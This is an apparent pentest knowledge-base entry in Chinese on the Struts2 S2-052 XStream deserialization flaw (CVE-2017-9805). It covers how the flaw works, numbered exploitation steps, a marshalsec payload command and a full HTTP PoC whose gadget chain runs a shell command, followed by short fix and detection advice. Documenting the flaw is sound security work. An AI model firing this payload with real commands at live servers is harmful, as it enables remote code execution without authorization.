---
id: web-java-framework-struts2-s2-052-rest-xstream-xml-rce
title: Struts2 S2-052（CVE-2017-9805）：REST 插件按 Content-Type=application/xml 走 XStream 反序列化，XML 标签指定类名 + ImageIO gadget 执行命令
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-rest-plugin-xstream-xml-deserialization-rce
tags:
- java
- struts2
- xstream
- deserialization
- rest-plugin
- rce
- cve-2017-9805
- xml
- gadget
cve:
- CVE-2017-9805
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: Struts 2.1.2 - Struts 2.3.33, Struts 2.5 - Struts 2.5.12
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:51+08:00'
  notes: 已对照原文全文核对：REST 插件 Content-Type/扩展名映射表、XStream 标签指定类名、ImageIO gadget PoC XML 与 marshalsec 生成命令、影响版本 2.1.2-2.3.33/2.5-2.5.12 均与原文一致
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-052-rest-xstream-xml-rce/
draft: false
kb_aliases:
- S2-052
- CVE-2017-9805
- Struts2 REST XStream
- XStream 反序列化 RCE
- marshalsec XStream ImageIO
- orders xml 注入
- Struts2 REST 插件 RCE
---

## 一句话结论

Struts2 REST 插件按 Content-Type 或 URI 扩展名选择数据解析方式：`application/xml`（或 `.xml`）交给 XStream，旧版 XStream 默认允许 XML 标签名/`class` 属性直接指定实例化类；攻击者把 ProcessBuilder/ImageIO gadget 的 XML 作为 body 发送到 REST 端点（如 `POST /orders/3`），即可在服务器上执行命令（响应 500 但命令已执行）。

## 原理

- REST 插件（struts2-rest-plugin）根据 Content-Type 或 URI 扩展名判断用户传入数据包类型，映射为：xml / application/xml → xstream；json / application/json → jsonlib 或 jackson（可选）；xhtml、application/x-www-form-urlencoded、multipart/form-data → 无解析。
- jsonlib 无法引入任意对象；而 XStream 在默认情况下（1.5.x 以前）可以引入任意对象，方法是直接通过 XML 的 tag name 指定需要实例化的类名：`<classname></classname>` 或 `<paramname class="classname"></paramname>`。
- 所以通过反序列化引入任意类，找一个 Struts2 库中适用的 gadget 即可造成 RCE；原文实测 marshalsec 的多种 XStream payload 中只有 ImageIO 这条（`javax.imageio.spi.FilterIterator` + `javax.imageio.ImageIO$ContainsFilter` → `ProcessBuilder`，外层 `jdk.nashorn.internal.objects.NativeString` 触发）可用。
- 原文 PoC 的 ProcessBuilder 执行 `/usr/bin/touch /tmp/vuln`，响应 500 但文件真的产生。
- payload 生成：`mvn clean package -DskipTests` 构建 marshalsec 后，`java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.XStream ImageIO <cmd> >1.txt`（找一个 Struts2 也支持的 XStream payload）。
- 影响版本（原文）：Struts 2.1.2 - Struts 2.3.33，Struts 2.5 - Struts 2.5.12。

## 触发条件

- 目标为受影响版本的 Struts2 且启用 REST 插件（struts2-rest-plugin）。
- 存在 REST 端点（如 `/orders/3`、`/orders`，或编辑保存时的 `POST /orders/<n>`、`/orders.xhtml?statusCode=303`）。
- 能把 Content-Type 改为 `application/xml`（或用 `.xml` 扩展名）并提交 XML body。
- classpath 中存在可用 XStream gadget（原文用 ImageIO + ProcessBuilder）。

## 利用步骤

1. 找 REST 端点：原文环境直接访问 `http://host:8081/orders`（GET/改 method 加 body 并改 Content-Type 为 xml 即可）；或编辑页面 `/orders/3/edit` 保存时抓 `POST /orders/<n>`。
2. 用 marshalsec 生成 XStream ImageIO payload 或直接用原文 PoC XML 并把命令换成目标命令。
3. 把请求改为 `Content-Type: application/xml`，body 换成恶意 XML。
4. 响应 500 但命令已执行（原文 touch /tmp/vuln 成功，验证文件存在）。
5. 原文另提到编辑完后还有一个 `/orders.xhtml?statusCode=303` 请求：改 method、删 body、改 Content-Type 为 xml，文件名不要改（否则 404）。

## PoC

```http
POST /orders/3 HTTP/1.1
Host: 10.17.14.18:8081
Content-Length: 1655
Content-Type: application/xml
Connection: close

<map><entry><jdk.nashorn.internal.objects.NativeString> <flags>0</flags> <value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data"> <dataHandler> <dataSource class="com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource"> <is class="javax.crypto.CipherInputStream"> <cipher class="javax.crypto.NullCipher"> <initialized>false</initialized> <opmode>0</opmode> <serviceIterator class="javax.imageio.spi.FilterIterator"> <iter class="javax.imageio.spi.FilterIterator"> <iter class="java.util.Collections$EmptyIterator"/> <next class="java.lang.ProcessBuilder"> <command><string>/usr/bin/touch</string><string>/tmp/vuln</string> </command> <redirectErrorStream>false</redirectErrorStream> </next> </iter> <filter class="javax.imageio.ImageIO$ContainsFilter"> <method> <class>java.lang.ProcessBuilder</class> <name>start</name> <parameter-types/> </method> <name>foo</name> </filter> <next class="string">foo</next> </serviceIterator> <lock/> </cipher> <input class="java.lang.ProcessBuilder$NullInputStream"/> <ibuffer></ibuffer> <done>false</done> <ostart>0</ostart> <ofinish>0</ofinish> <closed>false</closed> </is> <consumed>false</consumed> </dataSource> <transferFlavors/> </dataHandler> <dataLen>0</dataLen> </value> </jdk.nashorn.internal.objects.NativeString> <jdk.nashorn.internal.objects.NativeString reference="../jdk.nashorn.internal.objects.NativeString"/> </entry> <entry> <jdk.nashorn.internal.objects.NativeString reference="../../entry/jdk.nashorn.internal.objects.NativeString"/> <jdk.nashorn.internal.objects.NativeString reference="../../entry/jdk.nashorn.internal.objects.NativeString"/> </entry> </map>
```

原文未在本库环境复跑。

## 变体与关联

- 同类 XStream gadget 复用：[[web-java-deserialization-xstream-cve-2020-26217-nashorn-base64data-filteriterator-processbuilder]]（同一 `NativeString/Base64Data/FilterIterator/ProcessBuilder` 结构）、[[web-java-deserialization-xstream-sortedset-dynamicproxy-eventhandler-processbuilder]]。
- Struts2 其它入口：[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]、[[web-java-framework-struts2-s2-046-multipart-filename-ognl-rce]]、[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]。
- 边界：新版 XStream 已加白名单；未启用 REST 插件或 Content-Type 非 xml 时不可打。

## 检测与防御

- 升级到修复 S2-052 的 Struts2 版本；XStream 反序列化不可信 XML 时配置白名单。
- 检测：REST 端点出现 `Content-Type: application/xml` 且 body 含 `ProcessBuilder`、`javax.imageio`、`NativeString`、`<map><entry>` 等特征；响应 500 的异常 XML 请求。
